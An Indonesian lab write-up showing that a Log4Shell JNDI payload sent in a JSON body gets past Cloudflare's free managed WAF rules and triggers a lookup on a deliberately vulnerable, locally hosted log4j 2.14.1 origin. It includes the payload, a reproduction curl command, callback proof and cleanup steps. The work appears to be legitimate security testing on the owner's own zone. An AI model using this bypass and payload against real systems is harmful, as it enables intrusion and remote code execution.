# WAF bypass -> origin execution (log4j lab)

Tanggal: 2026-12-08. Zone: `nusarouter.web.id` (Cloudflare milik owner). Semua konfigurasi sementara sudah dihapus.

## Rangkaian

```
client -> Cloudflare (Managed Free Ruleset) -> Cloudflare Tunnel waf-lab.nusarouter.web.id
       -> origin lokal: Java 17 + log4j-core 2.14.1 (HTTP server)
       -> payload ${jndi:ldap://127.0.0.1:1389/a} -> listener LDAP palsu mencatat koneksi
```

Origin: `labs/log4j-origin/` (`App.java`, `Dockerfile`, `docker-compose.yml`, `log4j2.xml`).
Listener LDAP palsu ada di dalam App (port 1389) dan menulis `proof/ldap-callback.txt`.

## Hasil

| Request | WAF | Origin | Callback |
|---|---|---|---|
| `X-Api-Version: ${jndi:...}` | **403** | tidak tercapai | tidak ada |
| body JSON `{"x":"${jndi:...}"}` | **200** | diproses | **CONNECT + BER bind** |

Bukti callback (isi `proof-ldap-callback.txt`):

```
CONNECT from /127.0.0.1:58886
first-bytes 300c020101600702010304008000
```

`300c...` adalah LDAP BindRequest BER dari log4j JNDI lookup. Artinya payload yang lolos WAF benar-benar dieksekusi sebagai lookup di origin.

## Arti

Ini bukan lagi "WAF tidak memblokir string": rantainya lengkap sampai **JNDI lookup dieksekusi** oleh origin. Langkah berikutnya di dunia nyata adalah LDAP server yang mengembalikan referral ke class berbahaya -> RCE (dibatasi oleh mitigasi JDK modern, tapi lookup-nya sendiri sudah terbukti).

## Reproduksi

```bash
cd labs/log4j-origin
docker compose up -d --build
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://127.0.0.1:18080/x \
  -H 'Content-Type: application/json' --data '{"x":"${jndi:ldap://127.0.0.1:1389/a}"}'
cat proof/ldap-callback.txt
```

Untuk WAF di depan: tunnel Cloudflare + managed ruleset, lalu bandingkan header vs body.

## Cleanup yang sudah dilakukan

- Managed Free Ruleset deployment: dihapus.
- Redirect rule zone: dikembalikan ke ekspresi asli.
- DNS `waf-lab.nusarouter.web.id`: dihapus.
- Tunnel `waf-lab`: dihapus, `cloudflared` dimatikan.
- Container log4j lab: `docker compose down -v`.

## Catatan keamanan

Jangan pakai log4j 2.14.1 di luar lab. Origin ini sengaja rentan dan hanya listen di 127.0.0.1 saat lab.
